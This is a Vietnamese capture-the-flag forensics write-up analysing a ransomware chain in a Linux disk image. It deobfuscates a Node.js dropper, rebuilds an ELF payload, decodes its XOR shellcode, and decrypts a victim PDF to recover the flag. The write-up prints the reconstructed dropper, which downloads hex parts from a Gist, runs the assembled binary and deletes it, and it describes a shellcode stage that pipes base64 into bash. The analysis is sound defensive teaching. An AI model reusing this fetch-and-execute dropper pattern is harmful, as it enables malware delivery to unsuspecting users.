---
title: 'Write-up DFIR: Shiunji-Ouka'

---

# Write-up DFIR: Shiunji-Ouka 
# (Medium) 




## 1. Phân tích đề bài

> I kinda wanted to try out a project my friend made (he is Chizuru's fiancé), so I downloaded it into my machine and followed the project guide exactly. But out of nowhere, I couldn't open one of my important document files. WTF is happening? Flag format INTECHFEST{...}

-downloaded a project my friend made: cần kiểm tra về Project, Download hoặc lịch sử tải về trên trình duyệt của máy nạn nhân

-couldn't open one of my important document files: File tài liệu bị hỏng hoặc bị mã hóa. Cần xác định file nào và hỏng thế nào

-out of nowhere: Hành động xảy ra ngầm khi chạy project

## Suy nghĩ hướng đi 
1. Project là gì, nằm ở đâu, được chạy bằng lệnh nào?
2. Bên trong project có đoạn mã nào gây hại?
3. Mã đó mã hóa file bằng thuật toán gì, khóa ở đâu?
4. Giải mã file tài liệu thế nào để lấy flag?

![image](https://hackmd.io/_uploads/S1MR6JkeQe.png)


## 2. Làm quen với image

### 2.1 Phân tích file .ad1

Giải nén bài được file `shiunji-ouka.ad1`, mở bằng FTK Imager. Nhãn **Custom Content Image(\[Multi\]) \[AD1\]** với gốc `dist:C:\dist` cho biết đây là ảnh logical nên:

- Không có vùng unallocated, không thể carve file đã xóa.
- Cấu trúc là hệ thống Linux (`home`, `root`, `var`, `run`, `snap`, `tmp`, `media`). Sự có mặt của `gnome-42-2204` và `core22` cho thấy Ubuntu 22.04 Desktop, user chính là `esteh`.
- Cây thư mục chỉ hiện thư mục. File (kể cả file ẩn như `.bash_history`) phải bấm vào thư mục mới thấy ở panel phải.

### 2.2 Sắp xếp timeline

- **Date Modified (30/4 → 3/5/2025)** đây chính là timeline chính . Các thư mục mới nhận file lúc copy (`apt`, `journal`, `cups`...) cũng mang mtime 7/25/2025, bỏ qua.

### 3.3 Phân loại dữ kiện của Evidence Tree

Cần xác định được: *thư mục này do hệ điều hành tự sinh hay do hành động của người dùng?*

| Nhóm | Ví dụ | Xử lý |
| --- | --- | --- |
| Nhiễu | `.cache/mesa_shader_cache_db/part0..49`, `gstreamer-1.0`, `ibus`, `evolution`, `/var/cache/man/*`, `/run/*`, `/tmp/systemd-private-*` | Bỏ qua |
| Dấu vết người dùng | `Documents`, `Downloads`, `Project`, `.bash_history`, `.cache/pip`, `snap/firefox/...`, `.local/share/Trash`, `/var/log/*` | Khai thác |
| Bất thường | `Project` (không phải thư mục chuẩn của Ubuntu), `pip/wheels/...`, hai profile Firefox, `.ssh` của root | Soi kỹ |


![image](https://hackmd.io/_uploads/SkvfbxJx7x.png)


## 3.Khai thác

### 3.1 File tài liệu bị hỏng

`/home/esteh/Documents/02-05-2025-15-01-UTC+7_report_general.pdf` là file duy nhất trong `Documents`, dài 233,968 byte. Hex view cho thấy header là `FE B0 D3 77 52 8C 44 A4 F0 59 C6 F9 AF 3F ED 5D`, **không phải** `%PDF` (`25 50 44 46`). Dữ liệu trông ngẫu nhiên và kích thước chia hết cho 16 (14,623 × 16), nên nghi là đã mã hóa bằng block cipher. Đuôi `.pdf` vẫn giữ nguyên.

![image](https://hackmd.io/_uploads/SyDdfx1xQe.png)

Export file pdf ra và mở thử xem có đúng là file bị khóa hay không 
![image](https://hackmd.io/_uploads/S1I3fx1gmg.png)

Xác nhận đây chính là file nạn nhân download về nhưng không mở được

### 3.2 Khai thác Cache pip và thumbnail 

- `.cache/pip` có `pypdf` (trong `http-v2`) và `svglib-1.5.1` (trong `wheels`, kèm `origin.json`), mtime 2/5/2025 khoảng 14:17-14:18. Lúc đầu nghi gói pip bị cài cắm, nhưng về sau thấy chúng chỉ là vỏ bọc.
- `.cache/thumbnails/large/77c9...png` là ảnh nhỏ của một tài liệu mẫu (ảnh anime, dòng 'Trust me, the flag is here!'). Đây chỉ là ảnh đánh lừa ^^

![image](https://hackmd.io/_uploads/B1tJEl1eme.png)
![image](https://hackmd.io/_uploads/SJ0g4lyxml.png)



### 3.3 lKhai thác .bash_history

File dài 388 byte. 90 byte đầu hiển thị ký tự rác, phần sau là lệnh rõ:

![image](https://hackmd.io/_uploads/SJfZBx1xQl.png)



**Giải mã 90 byte đầu.** Các ký tự như `ï`, `í`, `ø`... là byte ≥ 0x80 hiển thị theo cp1252. Đổi lại thành byte rồi thử XOR 256 khóa 1 byte, chỉ khóa `0x8C` cho văn bản sạch:

```
cat .bash_history
cat /dev/null > ~/.bash_history
cat .bash_history
history -a
history -a
```

 Ý nghĩa: ai đó đã **xóa sạch lịch sử cũ** bằng `cat /dev/null > ~/.bash_history` trước phiên ta thấy, nên các bước lấy project về (ví dụ `git clone`) đã mất. 


![image](https://hackmd.io/_uploads/By_7dxJlmg.png)
Ở đây file chạy **./init.sh** 4 lần đang để lưu ý 

Phân tích thêm các file log để lọc xem có liên quan tới `init.sh` hay ko
Kết luận: log cho khung thời gian, nhưng không chứa nội dung `init.sh` 

![image](https://hackmd.io/_uploads/Hy10_x1gQx.png)

## 3.4 Tìm kiếm ctf-book để bị hacker xóa
![image](https://hackmd.io/_uploads/HyQG3g1e7g.png)

-Tìm kiếm lịch sử trình duyệt phát hiện các file sqlit chứa dữ liệu của firefox tuy nhiên chỉ có file `places.sqlite` không bị mã hóa hoặc ghi đè dữ liệu các file .js và .sqlite khác đều bị 

-Export file và phân tích có được url chứa ctf-book :`https://github.com/jonscafe/ctf-book`
![image](https://hackmd.io/_uploads/rksSTgkx7x.png)



## 4. Tìm nguồn mã độc: repo ctf-book
Truy cập theo url thấy ngay file `init.sh`
![image](https://hackmd.io/_uploads/Sk710lJe7x.png)


Tên thư mục `ctf-book` và `init.sh` trong history đủ để tìm repo công khai `jonscafe/ctf-book` trên GitHub. Nội dung `init.sh`:
![image](https://hackmd.io/_uploads/ryv1yZylQe.png)



`util.js` chỉ có một dòng, 6.44 KB, toàn tên biến dạng `_0x2b963d`, tức đã bị làm rối.



## 5. Giải mã util.js 
script :
```

"""Giai ma tinh util.js (obfuscator.io): mo phong vong xoay mang chuoi roi tra cuu cac chi so duoc goi.

import re, math
# string array exactly as in the sample (decoded from \x escapes by hand-free Python below)
raw = [
 r'\x31\x36\x38\x77\x44\x4a\x77\x79\x73', r'\x37\x30\x67\x50\x51\x62\x61\x6b', r'\x74\x72\x69\x6d',
 r'\x32\x55\x59\x4d\x6d\x47\x74', r'\x63\x68\x6d\x6f\x64\x53\x79\x6e\x63',
 r'\x35\x38\x31\x37\x37\x34\x48\x4e\x4b\x66\x73\x64', r'\x31\x31\x34\x37\x37\x34\x36\x30\x76\x6c\x47\x77\x6c\x6e',
 r'\x33\x36\x55\x4f\x6e\x6b\x43\x4d', r'\x31\x33\x31\x33\x37\x33\x33\x33\x4a\x55\x4d\x62\x71\x75',
 r'\x77\x72\x69\x74\x65\x46\x69\x6c\x65\x53\x79\x6e\x63', r'\x39\x35\x33\x34\x35\x53\x43\x44\x4d\x6a\x69',
 r'\x66\x72\x6f\x6d', r'\x34\x37\x33\x31\x36\x30\x39\x4f\x78\x6a\x45\x4a\x69',
 r'\x75\x6e\x6c\x69\x6e\x6b\x53\x79\x6e\x63',
 'URL2',  # placeholder, filled below
 r'\x67\x65\x74', r'\x65\x6e\x64', r'\x65\x78\x69\x73\x74\x73\x53\x79\x6e\x63', r'\x68\x65\x78',
 r'\x31\x33\x38\x36\x33\x33\x38\x31\x6e\x63\x73\x42\x42\x73', r'\x36\x32\x36\x38\x36\x38\x53\x53\x72\x73\x77\x71',
 r'\x64\x61\x74\x61', r'\x38\x70\x5a\x4d\x42\x73\x58', r'\x72\x65\x70\x6c\x61\x63\x65',
 r'\x63\x68\x69\x6c\x64\x5f\x70\x72\x6f\x63\x65\x73\x73',
]
dec = lambda s: re.sub(r'\\x([0-9a-f]{2})', lambda m: chr(int(m.group(1),16)), s)
prefix = dec(r'\x68\x74\x74\x70\x73\x3a\x2f\x2f\x67\x69\x73\x74\x2e\x67\x69\x74\x68\x75\x62\x75\x73\x65\x72\x63\x6f\x6e\x74\x65\x6e\x74\x2e\x63\x6f\x6d\x2f\x6a\x6f\x6e\x73\x63\x61\x66\x65\x2f\x39\x62\x33\x32\x38\x36\x61\x31\x36\x38\x37\x36\x31\x61\x33\x64\x63\x39\x36\x35\x35\x36\x34\x61\x33\x36\x36\x30\x36\x64\x39\x35\x2f\x72\x61\x77\x2f\x64\x62\x64\x37\x63\x64\x64\x30\x32\x34\x34\x32\x37\x63\x36\x66\x63\x34\x38\x63\x34\x37\x63\x34\x61\x36\x61\x32\x63\x31\x31\x39\x39\x36\x61\x64\x36\x63\x66\x37\x2f')
f1 = dec(r'\x31\x2e\x39\x66\x39\x32\x32\x35\x37\x37\x61\x30\x36\x65\x39\x37\x34\x33\x37\x32\x66\x35\x39\x64\x32\x62\x62\x65\x34\x37\x33\x37\x38\x61\x63\x36\x33\x32\x37\x31\x61\x35\x33\x39\x35\x66\x66\x61\x36\x35\x65\x63\x34\x61\x62\x39\x31\x33\x34\x37\x65\x66\x39\x33\x30\x38\x2e\x68\x65\x78')
f2 = dec(r'\x32\x2e\x30\x36\x39\x30\x33\x65\x63\x37\x39\x34\x39\x61\x66\x65\x66\x38\x62\x64\x35\x38\x64\x61\x65\x66\x64\x38\x31\x64\x39\x30\x62\x32\x63\x65\x32\x65\x36\x62\x34\x39\x37\x38\x33\x35\x66\x31\x31\x66\x34\x39\x33\x66\x62\x33\x35\x39\x66\x30\x30\x39\x38\x33\x32\x62\x2e\x68\x65\x78')
f3 = dec(r'\x33\x2e\x34\x36\x64\x37\x64\x37\x64\x33\x64\x33\x32\x35\x34\x36\x31\x62\x33\x30\x38\x37\x31\x37\x30\x37\x64\x62\x33\x30\x35\x35\x35\x32\x32\x63\x34\x33\x35\x31\x64\x38\x35\x63\x61\x35\x34\x66\x38\x35\x36\x61\x31\x38\x34\x64\x38\x38\x35\x66\x31\x62\x35\x30\x38\x39\x2e\x68\x65\x78')
f4 = dec(r'\x34\x2e\x33\x31\x64\x31\x66\x33\x30\x64\x65\x66\x37\x34\x31\x36\x36\x34\x33\x63\x32\x32\x36\x33\x35\x65\x66\x32\x38\x36\x38\x30\x63\x33\x38\x61\x36\x38\x38\x63\x35\x66\x33\x66\x35\x30\x31\x61\x61\x39\x61\x61\x63\x66\x39\x33\x63\x62\x65\x64\x66\x35\x38\x37\x63\x63\x2e\x68\x65\x78')
arr = [dec(s) for s in raw]
arr[14] = prefix + f2

def parseInt(s):
    m = re.match(r'\s*([+-]?\d+)', s)
    return float(m.group(1)) if m else float('nan')
OFF = 0x1bf
def formula(a):
    g = lambda i: a[i-OFF]
    p = lambda i: parseInt(g(i))
    h = lambda *xs: sum(xs)
    try:
        v = (-p(0x1d7)/(-0x1*-0x212b+0x6*-0x359+-0x117*0xc)*(p(0x1c0)/(0xc26+0x25ec+-0x3210))
             + p(0x1c7)/(0x391+-0x1*0x1f4b+0x1bbd)
             + p(0x1d4)/(-0x1e33+-0x4a8+0x22df)*(p(0x1c5)/(0x17*-0x14e+0x1*0x1e0e+-0x7))
             + -p(0x1c1)/(-0x61b*-0x6+-0x11b0+0x1*-0x12ec)
             + p(0x1ce)/(-0x1c4a+0x5f1+0x10*0x166)*(-p(0x1d1)/(0x487+0x13d9+-0x29*0x98))
             + p(0x1cf)/(0xc9*0x13+-0x1*0x189b+-0x1*-0x9b9)*(-p(0x1d5)/(-0x1c50+0x4e1*0x1+0x1779))
             + p(0x1c3)/(0x1a15+-0x1d0b+0x301)*(p(0x1c2)/(0x1b31*0x1+-0xa9*-0x28+0x358d*-0x1)))
    except ZeroDivisionError:
        return float('nan')
    return v
target = 0x1d52a5+-0x7fcbe+-0x61a60
n = 0
while True:
    v = formula(arr)
    if v == target: break
    arr.append(arr.pop(0)); n += 1
    if n > 1000: raise SystemExit('no convergence')
print('rotations:', n, 'target', target)
for idx in [0x1bf,0x1c4,0x1c6,0x1c8,0x1c9,0x1ca,0x1cb,0x1cc,0x1cd,0x1d0,0x1d2,0x1d3,0x1d6]:
    print(hex(idx), '->', arr[idx-OFF][:60])
print('chmod mode:', oct(0x208e+0x1dbc+0x6b5*-0x9))
print('binaryName:', dec(r'\x2e\x2f\x73\x63\x30\x64\x36\x34'))
print('modules:', dec(r'\x68\x74\x74\x70\x73'), dec(r'\x66\x73'))
parts = [prefix+f1, arr[0x1c9-OFF], prefix+f3, prefix+f4]
for i,u in enumerate(parts,1): print(i, u)

```
![image](https://hackmd.io/_uploads/Bkk_xbkxmg.png)


### 6 Mã sau khi giải

```js
const https = require('https');
const fs = require('fs');
const { execFile } = require('child_process');
const parts = [URL1, URL2, URL3, URL4];      // 4 file .hex trên GitHub Gist
const binaryName = './sc0d64';

function fetchHex(url) {                      // tải một phần, trả về chuỗi đã trim
  return new Promise((resolve, reject) => {
    https.get(url, res => {
      let data = '';
      res.on('data', c => data += c);
      res.on('end', () => resolve(data.trim()));
    }).on('error', reject);
  });
}

(async () => {
  try {
    let hex = '';
    for (const p of parts) hex += (await fetchHex(p)).replace(/[^0-9a-fA-F]/g, '');
    fs.writeFileSync(binaryName, Buffer.from(hex, 'hex'));   // ghép 4 phần thành ELF
    fs.chmodSync(binaryName, 0o755);
    if (!fs.existsSync(binaryName)) return;
    const child = execFile(binaryName, () => {});            // chạy payload
    child.on('exit', () => fs.unlinkSync(binaryName));       // xóa dấu vết
  } catch (e) {}                                             // nuốt mọi lỗi
})();
```

### 6.1 Giải thích hành vi

- **Dropper nhiều phần:** payload chia thành 4 file hex nhỏ trên Gist công khai, nên repo không chứa file nhị phân nào (quét tĩnh khó thấy). URL có mã revision `dbd7cdd0...` nên nội dung được ghim cố định.
- **Chạy từ thư mục hiện tại:** `init.sh` chạy ở gốc `ctf-book`, nên `sc0d64` nằm ở đó và bị xóa ngay sau khi chạy xong, vì vậy không còn trên đĩa (chưa kể `rm -rf ctf-book` về sau).
- **Né dấu vết:** mọi lỗi bị nuốt (`try/catch` rỗng), nạn nhân không thấy gì bất thường.


## 7. Dựng lại payload sc0d64

Tải 4 file `.hex` từ các URL ở mục 6 (PowerShell `Invoke-WebRequest`), rồi ghép đúng như `util.js` làm: bỏ ký tự không phải hex, nối theo thứ tự 1 đến 4, đổi hex sang nhị phân. Kết quả:

- Kích thước **15,784 byte** (khớp: 4 file hex, mỗi file khoảng 8 KB).
- 4 byte đầu `7f 45 4c 46` = **ELF**.
- SHA-256: `2997ead26d8099c6ac57a1efbf41f59c0e31c3f693f6580ab8352b99d5bfcbeb`.

```python
import re, glob, hashlib

files = sorted(glob.glob("*.hex"))              # 1., 2., 3., 4. xếp đúng thứ tự
print(files)

for f in files:                                  # so với đoạn hash trong tên file
    print(hashlib.sha256(open(f, "rb").read()).hexdigest(), f)

h = "".join(re.sub(r"[^0-9a-fA-F]", "", open(f).read()) for f in files)
data = bytes.fromhex(h)
open("sc0d64.bin", "wb").write(data)

print("size:", len(data), "| magic:", data[:4].hex())
print("sha256:", hashlib.sha256(data).hexdigest())
```



## 8. Phân tích tĩnh sc0d64

### 8.1 Triage

Lệnh phân tích 

```
file sc0d64.bin
readelf -h sc0d64.bin
readelf -d sc0d64.bin
readelf -S -W sc0d64.bin
readelf --dyn-syms -W sc0d64.bin
strings -a -n 4 sc0d64.bin
objdump -d -M intel -j .text sc0d64.bin
objdump -s -j .rodata sc0d64.bin
objdump -s -j .data sc0d64.bin
objdump -D -M intel -j .data --start-address=0x4020 --stop-address=0x4047 sc0d64.bin
```

Quan sát:

- ELF 64-bit PIE, liên kết động, chỉ cần libc, bị strip. `.text` rất nhỏ (khoảng 900 byte), `.rodata` khoảng 208 byte nhưng `.data` tới khoảng 1.3 KB, lớn bất thường cho một chương trình đơn giản: nghi chứa code hoặc dữ liệu nhúng.


![image](https://hackmd.io/_uploads/H1PJM7lgXl.png)
Bảng import cho thấy chương trình lấy biến môi trường và duyệt thư mục (getenv, nftw), mở và đọc đầu file (fopen, fread), và tra hàm lúc chạy (dlopen, dlsym). Các hàm mmap, memcpy, exit không có trong bảng import: chương trình giấu chúng và chỉ tra bằng dlsym khi chạy.
![image](https://hackmd.io/_uploads/S1jDQ7llmg.png)
Các chuỗi trong file xác nhận hành vi: HOME và %PDF cho thấy chương trình tìm tài liệu trong thư mục home, cancelled là thông báo khi không có mục tiêu, và mmap, memcpy, exit là tên các hàm sẽ được tra bằng dlsym
![image](https://hackmd.io/_uploads/HJNmEXxeQl.png)



### 8.2 Shellcode trong .data

### 8.2 Shellcode trong .data

Loader dùng `mmap` xin một vùng nhớ 0x4c8 byte có quyền thực thi, `memcpy` từ `.data` (0x4020) vào đó rồi gọi nó (Hình 8.4). Vùng 0x4c8 byte này bắt đầu bằng một **stub giải mã XOR** kiểu msfvenom x64/xor:

```
48 31 c9 | 48 81 e9 6c ff ff ff | 48 8d 05 ef ff ff ff | 48 bb ff cb 1c 8a f0 83 f2 15 | 48 31 58 27 | 48 2d f8 ff ff ff | e2 f4
```

- `sub rcx, -0x94` : lặp **148 vòng** .
- `movabs rbx, 0x15f283f08a1ccbff`: nạp khóa XOR. objdump in hằng số theo kiểu đảo byte; thứ tự byte thật trong file là **`ff cb 1c 8a f0 83 f2 15`**, đây là thứ tự dùng khi XOR.
- `xor [rax+0x27], rbx`, `sub rax, -8` (cộng 8), `loop`: XOR từng khối 8 byte. `rax` trỏ về đầu stub (0x4020) nên dữ liệu mã hóa bắt đầu tại 0x4020 + 0x27 = 0x4047, ngay sau stub dài 39 byte.

![image](https://hackmd.io/_uploads/HySv87xg7g.png)

Giải mã (file offset = vaddr − 0x1000 với `.data`) ra shellcode dạng `execve`: chuỗi `/bin/sh`, `-c` và `echo '<base64>' | base64 -d | bash`

script:
```python
import re, sys, base64

d = open(sys.argv[1], "rb").read()

# chu ky stub:  48 31 c9 | 48 81 e9 <imm32> | 48 8d 05 ef ff ff ff | 48 bb <key 8B> | 48 31 58 27 | 48 2d f8 ff ff ff | e2 f4
sig = re.compile(rb"\x48\x31\xc9\x48\x81\xe9(....)\x48\x8d\x05\xef\xff\xff\xff\x48\xbb(........)\x48\x31\x58\x27\x48\x2d\xf8\xff\xff\xff\xe2\xf4", re.S)
m = sig.search(d)
if not m:
    sys.exit("khong thay stub XOR")
count = -int.from_bytes(m.group(1), "little", signed=True)   # sub rcx, -N  ->  N vong lap
key = m.group(2)
start = m.start()
print(f"stub o offset file {start:#x}, khoa XOR 8 byte = {key.hex()}, so vong = {count} ({count*8} byte)")

enc = d[start + 0x27 : start + 0x27 + count * 8]               # payload bat dau sau stub 0x27 byte
dec = b"".join(bytes(b ^ k for b, k in zip(enc[i:i + 8], key)) for i in range(0, len(enc), 8))
open("shellcode_decoded.bin", "wb").write(dec)
print("da ghi shellcode_decoded.bin (", len(dec), "byte )")

for s in re.findall(rb"[ -~]{6,}", dec):                        # chuoi in duoc
    print("string:", s.decode()[:120])

mm = re.search(rb"echo '([A-Za-z0-9+/=]+)' \| base64 -d \| bash", dec)
if mm:
    print("\n=== lenh sau khi base64 -d (chi in ra, khong chay) ===")
    print(base64.b64decode(mm.group(1)).decode())
```
![image](https://hackmd.io/_uploads/HkAr7b1l7l.png)

Các thành phần chính:

- Dùng thư viện `cryptography` (AES-CBC, PKCS7) và `secrets.token_bytes`.
- Thư mục đích là `pathlib.Path(pwd.getpwuid(os.getuid()).pw_dir)`, tức thư mục home của user đang chạy.
- **Khóa AES-256 cứng:** `07d4ac3681724a0f21db6703616a8ab2499ba42d0955937c31f22a7de03b5e1f`.
- Mã hóa **mọi file thường dưới 1 MiB** trong home, đệ quy (`rglob('*')`), ghi đè tại chỗ, tên và đuôi giữ nguyên.


## 9. Giải mã file PDF và lấy flag

### 9.1 Hai lỗi trong cách mã hóa


Dòng ghi file có dạng `f.write_bytes(iv := tb(16) + enc(f.read_bytes(), k, iv := tb(16)))`.

1. **IV không được lưu.** `tb(16)` được gọi **hai lần**: một lần cho 16 byte ghi vào đầu file, một lần khác làm IV truyền vào `enc`. Hai giá trị khác nhau, nên 16 byte đầu file chỉ là rác còn IV thật bị mất. Với CBC, mất IV chỉ làm hỏng khối bản rõ đầu tiên (`P0 = D(C0) xor IV`). Các khối sau dùng khối mã liền trước làm IV nên vẫn đúng.
2. **Phần đệm sai chuẩn.** Hàm `enc` tạo hai đối tượng padder khác nhau, kết quả là cuối file được đệm bằng các byte `0x10` thay vì PKCS7 chuẩn. Chỉ cần cắt các byte `0x10` ở cuối.

### 9.2 Công thức khôi phục

| Bước  |
| --- |
| File mã hóa | 233,968 byte |
| Bỏ 16 byte đầu (rác) | 233,952 byte bản mã |
| Giải mã AES-256-CBC, IV = 16 byte 0 | Khối 0 sai, các khối khác đúng |
| Cắt byte `0x10` ở cuối | 233,936 byte |
| Dựng lại đúng 16 byte header `%PDF-1.7...` | Giữ nguyên offset xref |

script:
```python
import sys
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

KEY = bytes.fromhex("07d4ac3681724a0f21db6703616a8ab2499ba42d0955937c31f22a7de03b5e1f")

if len(sys.argv) != 3:
    sys.exit(__doc__)

data = open(sys.argv[1], "rb").read()
ct = data[16:]
if len(ct) % 16:
    sys.exit(f"ciphertext length {len(ct)} is not a multiple of 16 - wrong file?")

pt = Cipher(algorithms.AES(KEY), modes.CBC(bytes(16))).decryptor().update(ct)
print("garbled block 0:", pt[:16].hex())

pt = pt.rstrip(b"\x10")                              # payload pads with 0x10 bytes
if not pt.startswith(b"%PDF-"):                      # rebuild exactly 16 header bytes so xref offsets stay valid
    pt = b"%PDF-1.7\n%\xe2\xe3\xcf\xd3\n\n" + pt[16:]

open(sys.argv[2], "wb").write(pt)
print("wrote", sys.argv[2], len(pt), "bytes")
print("contains INTECHFEST{ in raw bytes:", b"INTECHFEST{" in pt)
```
### FLAG
![image](https://hackmd.io/_uploads/SkD84WJg7e.png)

**`INTECHFEST{easy_shellc0de_ransomw4re!_00ef83dbcc}`**



## 10. Chuỗi tấn công

```
Repo ctf-book (GitHub) -> nạn nhân chạy ./init.sh
  -> pip install -r requirements.txt        (vỏ bọc)
  -> node static/admin/js/util.js           (dropper bị làm rối)
       -> tải 4 phần hex từ Gist -> ghép ELF ./sc0d64 -> chmod 755 -> chạy -> tự xóa
            -> sc0d64: quét $HOME tìm PDF/PNG/JPEG/ZIP <= 1 MiB (không có: 'cancelled')
                 -> shellcode (XOR ff cb 1c 8a f0 83 f2 15) -> /bin/sh -c 'echo b64 | base64 -d | bash'
                      -> python3: AES-256-CBC mã hóa mọi file < 1 MiB trong $HOME, ghi README.txt
-> nạn nhân: rm -rf ctf-book, không mở được PDF
```




